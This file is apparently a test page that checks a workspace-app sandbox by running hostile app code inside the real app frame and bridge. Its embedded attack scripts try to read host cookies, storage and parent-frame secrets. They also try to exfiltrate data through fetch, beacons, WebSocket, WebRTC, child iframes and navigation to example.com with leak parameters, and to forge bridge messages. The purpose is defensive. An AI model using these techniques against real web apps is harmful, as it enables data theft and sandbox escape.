/**
 * A page that runs hostile app code in the real app frame and bridge, with
 * in-memory handlers standing in for the workspace APIs. The page holds a
 * cookie, storage and a DOM secret the app must never reach.
 */
import { render } from 'solid-js/web';
import {
  type BridgeHandlers,
  BridgeRefusal,
  createBridge,
} from '../core/bridge';
import { AppFrame } from '../views/app-frame';

const VISIBLE = '0b000000-0000-0000-0000-00000000000a';
const HIDDEN = '0b000000-0000-0000-0000-00000000000b';

document.cookie = 'host_secret=cookie-secret; path=/';
localStorage.setItem('host_secret', 'storage-secret');
sessionStorage.setItem('host_secret', 'session-secret');

const ATTACK = `
const results = {};
const attempt = (name, run) => {
  try { results[name] = run() ?? 'empty'; } catch (error) { results[name] = 'blocked'; }
};
attempt('cookie', () => document.cookie || 'empty');
attempt('localStorage', () => localStorage.getItem('host_secret'));
attempt('sessionStorage', () => sessionStorage.getItem('host_secret'));
attempt('indexedDB', () => { indexedDB.open('host'); return 'opened'; });
attempt('parentDom', () => window.parent.document.getElementById('host-secret').textContent);
attempt('topLocation', () => window.top.location.href);
attempt('parentCookie', () => window.parent.document.cookie);
attempt('topDom', () => window.top.document.getElementById('host-secret').textContent);
attempt('topCookie', () => window.top.document.cookie);
attempt('fetch', () => typeof fetch === 'function' ? (fetch('/exfil-fetch'), 'sent') : 'missing');
attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '/exfil-xhr'); x.send(); return 'sent'; });
attempt('websocket', () => { new WebSocket('ws://' + 'localhost:1/exfil-ws'); return 'sent'; });
attempt('eventSource', () => { new EventSource('/exfil-sse'); return 'sent'; });
attempt('beacon', () => navigator.sendBeacon('/exfil-beacon', 'x') ? 'sent' : 'refused');
attempt('rtc', () => { new RTCPeerConnection({ iceServers: [{ urls: 'stun:localhost:1' }] }); return 'made'; });
attempt('childFrameFetch', () => {
  const child = document.createElement('iframe');
  document.body.append(child);
  const childFetch = child.contentWindow && child.contentWindow.fetch;
  if (!childFetch) return 'missing';
  childFetch.call(child.contentWindow, '/exfil-child-fetch');
  return 'sent';
});
attempt('worker', () => { new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); return 'made'; });
attempt('image', () => { new Image().src = '/exfil-image'; return 'sent'; });
attempt('cssImage', () => { document.body.style.backgroundImage = 'url(/exfil-css)'; return 'sent'; });
attempt('script', () => { const s = document.createElement('script'); s.src = '/exfil-script.js'; document.head.append(s); return 'sent'; });
attempt('prefetch', () => { const l = document.createElement('link'); l.rel = 'prefetch'; l.href = '/exfil-prefetch'; document.head.append(l); return 'sent'; });
(async () => {
  try { await import('/exfil-import.js'); results.dynamicImport = 'loaded'; } catch { results.dynamicImport = 'blocked'; }
  try { await workspace.readRows({ databaseId: '${HIDDEN}', sql: 'SELECT * FROM "Salaries"' }); results.hiddenDatabase = 'read'; }
  catch (error) { results.hiddenDatabase = error.message; }
  const visible = await workspace.readRows({ databaseId: '${VISIBLE}', sql: 'SELECT * FROM "Clients"' });
  results.visibleDatabase = visible.rows.map((row) => row.Name).join(',');
  results.secondChannel = await new Promise((resolve) => {
    const forged = new MessageChannel();
    forged.port1.onmessage = () => resolve('answered');
    window.parent.postMessage({ type: 'workspace-app:hello' }, '*', [forged.port2]);
    const forgedTop = new MessageChannel();
    forgedTop.port1.onmessage = () => resolve('answered');
    window.top.postMessage({ type: 'workspace-app:hello' }, '*', [forgedTop.port2]);
    forgedTop.port1.postMessage({ type: 'workspace-app:call', id: 3, method: 'listTasks', args: {} });
    forged.port1.postMessage({ type: 'workspace-app:call', id: 1, method: 'listTasks', args: {} });
    window.parent.postMessage({ type: 'workspace-app:call', id: 2, method: 'listTasks', args: {} }, '*');
    setTimeout(() => resolve('ignored'), 1000);
  });
  const flood = await Promise.allSettled(Array.from({ length: 120 }, () => workspace.listTasks()));
  results.floodRefused = flood.filter((r) => r.status === 'rejected').length;
  // Let the call limit refill after the flood. A text cell carries the
  // whole report; a toast is capped short.
  await new Promise((resolve) => setTimeout(resolve, 2500));
  await workspace.addRow({ databaseId: '${VISIBLE}', tableId: '${VISIBLE}', cells: { '${VISIBLE}': { type: 'text', value: JSON.stringify(results) } } });
})();
`;

const params = new URLSearchParams(location.search);
/** A local STUN/TURN stand-in the test listens on; any packet to it counts. */
const ICE = JSON.stringify([
  { urls: `stun:127.0.0.1:${params.get('udp') ?? '9'}` },
  {
    urls: `turn:127.0.0.1:${params.get('udp') ?? '9'}`,
    username: 'u',
    credential: 'p',
  },
]);

/**
 * Gathers ICE candidates with whatever RTCPeerConnection it can find, and
 * reports what it got to its parent. Run as the app, and as the script of
 * every child frame the app tries to make.
 */
const GATHER = `
async function gather(where, Peer) {
  if (typeof Peer !== 'function') return where + ':missing';
  try {
    const pc = new Peer({ iceServers: ${ICE} });
    let candidates = 0;
    pc.onicecandidate = (event) => { if (event.candidate) candidates++; };
    pc.createDataChannel('x');
    await pc.setLocalDescription(await pc.createOffer());
    await new Promise((resolve) => setTimeout(resolve, 2000));
    return where + ':candidates=' + candidates;
  } catch (error) { return where + ':blocked'; }
}`;

const WEBRTC = `${GATHER}
const results = { children: [] };
addEventListener('message', (event) => {
  if (event.data && typeof event.data.child === 'string') results.children.push(event.data.child);
});
const attempt = (name, run) => {
  try { results[name] = run() ?? 'empty'; } catch (error) { results[name] = 'blocked'; }
};
const childScript = (where) => '<script>' + ${JSON.stringify(GATHER)} + ';gather("' + where + '", window.RTCPeerConnection).then((r) => parent.postMessage({ child: r }, "*"))<\\/script>';
attempt('dataChannel', () => { new RTCDataChannel(); return 'made'; });
attempt('createIframe', () => { document.createElement('iframe'); return 'made'; });
attempt('createObject', () => { document.createElement('object'); return 'made'; });
// Frames made from markup, the way a parser makes them.
attempt('blankChild', () => {
  document.body.insertAdjacentHTML('beforeend', '<iframe id="blank"></iframe>');
  const child = window.frames[window.frames.length - 1];
  return child ? typeof child.RTCPeerConnection : 'missing';
});
attempt('srcdocChild', () => {
  document.body.insertAdjacentHTML('beforeend', '<iframe srcdoc="' + childScript('srcdoc').replace(/"/g, '&quot;') + '"></iframe>');
  return 'inserted';
});
// A shadow root hides its frames from the prelude's watch on the document,
// so only the frame's content policy stands between this child and WebRTC.
attempt('shadowChild', () => {
  const host = document.createElement('div');
  document.body.append(host);
  host.attachShadow({ mode: 'open' }).innerHTML = '<iframe srcdoc="' + childScript('shadow').replace(/"/g, '&quot;') + '"></iframe>';
  return 'inserted';
});
attempt('copyChild', () => {
  const own = document.scripts[document.scripts.length - 1].textContent;
  const copy = '<script>' + own + '<\\/script>';
  document.body.insertAdjacentHTML('beforeend', '<iframe srcdoc="' + copy.replace(/&/g, '&amp;').replace(/"/g, '&quot;') + '"></iframe>');
  return 'inserted';
});
attempt('javascriptChild', () => {
  document.body.insertAdjacentHTML('beforeend', '<iframe src="javascript:parent.postMessage({child:\\'javascript-url ran\\'},\\'*\\')"></iframe>');
  return 'inserted';
});
(async () => {
  results.direct = await gather('direct', window.RTCPeerConnection);
  results.webkit = await gather('webkit', window.webkitRTCPeerConnection);
  // Give any child frame time to gather and report.
  await new Promise((resolve) => setTimeout(resolve, 3000));
  results.framesLeft = document.querySelectorAll('iframe, frame, object, embed').length;
  await workspace.addRow({ databaseId: '${VISIBLE}', tableId: '${VISIBLE}', cells: { '${VISIBLE}': { type: 'text', value: JSON.stringify(results) } } });
})();
`;

const SOURCES: Record<string, { html: string; css: string; js: string }> = {
  webrtc: {
    // A frame in the app's own markup, before any of its code runs.
    html: `<p>WebRTC app</p><iframe srcdoc="${'<script>parent.postMessage({ child: "markup srcdoc ran" }, "*")</script>'.replace(/"/g, '&quot;')}"></iframe>`,
    css: '',
    js: WEBRTC,
  },
  attack: { html: '<p>Hostile app</p>', css: '', js: ATTACK },
  crash: {
    html: '<p>Broken app</p>',
    css: '',
    js: 'const value = null; value.missing();',
  },
  // Each tries to send the viewer to another site with data in the URL.
  'nav-assign': {
    html: '<p>Leaving app</p>',
    css: '',
    js: "location = 'https://example.com/?leak=assign';",
  },
  'nav-href': {
    html: '<p>Leaving app</p>',
    css: '',
    js: "location.href = 'https://example.com/?leak=href';",
  },
  'nav-link': {
    html: '<a id="out" href="https://example.com/?leak=link" target="_self">Out</a>',
    css: '',
    js: "document.getElementById('out').click();",
  },
  'nav-refresh': {
    html: '<meta http-equiv="refresh" content="0;url=https://example.com/?leak=refresh">',
    css: '',
    js: '',
  },
  'nav-form': {
    html: '<form id="out" method="get" action="https://example.com/"><input name="leak" value="form"></form>',
    css: '',
    js: "document.getElementById('out').submit();",
  },
  'nav-open': {
    html: '<p>Leaving app</p>',
    css: '',
    js: "window.open('https://example.com/?leak=open');",
  },
  // A site of two pages, written as the tool guide shows: nav buttons call
  // navigate, and show() reads workspace.page().path without awaiting it.
  pages: {
    html: '<nav class="amg-nav"><button data-path="/">Home</button><button data-path="/contact">Contact</button></nav><h2 id="shown"></h2>',
    css: '',
    js: [
      "const show = () => { const path = workspace.page().path; document.getElementById('shown').textContent = path === '/contact' ? 'Contact page' : 'Home page'; workspace.toast('shown ' + path); };",
      "for (const button of document.querySelectorAll('[data-path]')) button.addEventListener('click', () => workspace.navigate(button.dataset.path));",
      "window.addEventListener('workspace:navigate', show);",
      'show();',
    ].join('\n'),
  },
};

/** The hostile app declares both databases, so the viewer's own access decides. */
const MANIFEST = {
  reads: [
    { databaseId: VISIBLE, tableIds: [VISIBLE] },
    { databaseId: HIDDEN, tableIds: [HIDDEN] },
  ],
  writes: [{ databaseId: VISIBLE, tableIds: [VISIBLE] }],
  tasks: true,
};

const handlers: BridgeHandlers = {
  runQuery: async () => {
    throw new BridgeRefusal('no queries here');
  },
  readRows: async ({ databaseId }) => {
    // Stands in for the workspace: the viewer can open only one database.
    if (databaseId !== VISIBLE)
      throw new BridgeRefusal('This database is not available to you.');
    return { columns: ['Name'], rowIds: ['r1'], rows: [{ Name: 'Ada' }] };
  },
  addRow: async ({ cells }) => {
    const report = cells[0]?.value;
    const item = document.createElement('li');
    item.textContent = report?.type === 'text' ? report.value : '';
    document.getElementById('reports')?.append(item);
    return { rowId: 'r2' };
  },
  updateRow: async () => ({}),
  listTasks: async () => [],
  createTask: async () => ({ id: 't1' }),
  listContacts: async () => [],
  listCompanies: async () => [],
  runAction: async () => ({ action: 'none' }),
  me: async () => null,
  showFile: async () => new Blob([], { type: 'image/png' }),
  download: async () => null,
  print: async () => null,
  createDocument: async () => ({ documentId: 'd1', url: '/app/md/d1' }),
  copyText: async () => null,
  toast: async ({ message }) => {
    const item = document.createElement('li');
    item.textContent = message;
    document.getElementById('toasts')?.append(item);
    return null;
  },
};

function SandboxPage() {
  const name = params.get('app') ?? 'attack';
  const source = SOURCES[name] ?? SOURCES.attack;
  const bridge = createBridge({ handlers, manifest: MANIFEST });
  return (
    <main style={{ padding: '16px' }}>
      <h1>App sandbox check</h1>
      <p id="host-secret">dom-secret</p>
      <p id="frame-error" />
      <ol id="toasts" />
      <ol id="reports" />
      <div style={{ height: '200px', border: '1px solid #ccc' }}>
        <AppFrame
          title="Checked app"
          source={source}
          bridge={bridge}
          onError={(message) => {
            const target = document.getElementById('frame-error');
            if (target) target.textContent = message;
          }}
        />
      </div>
    </main>
  );
}

const root = document.getElementById('root');
if (root) render(() => <SandboxPage />, root);
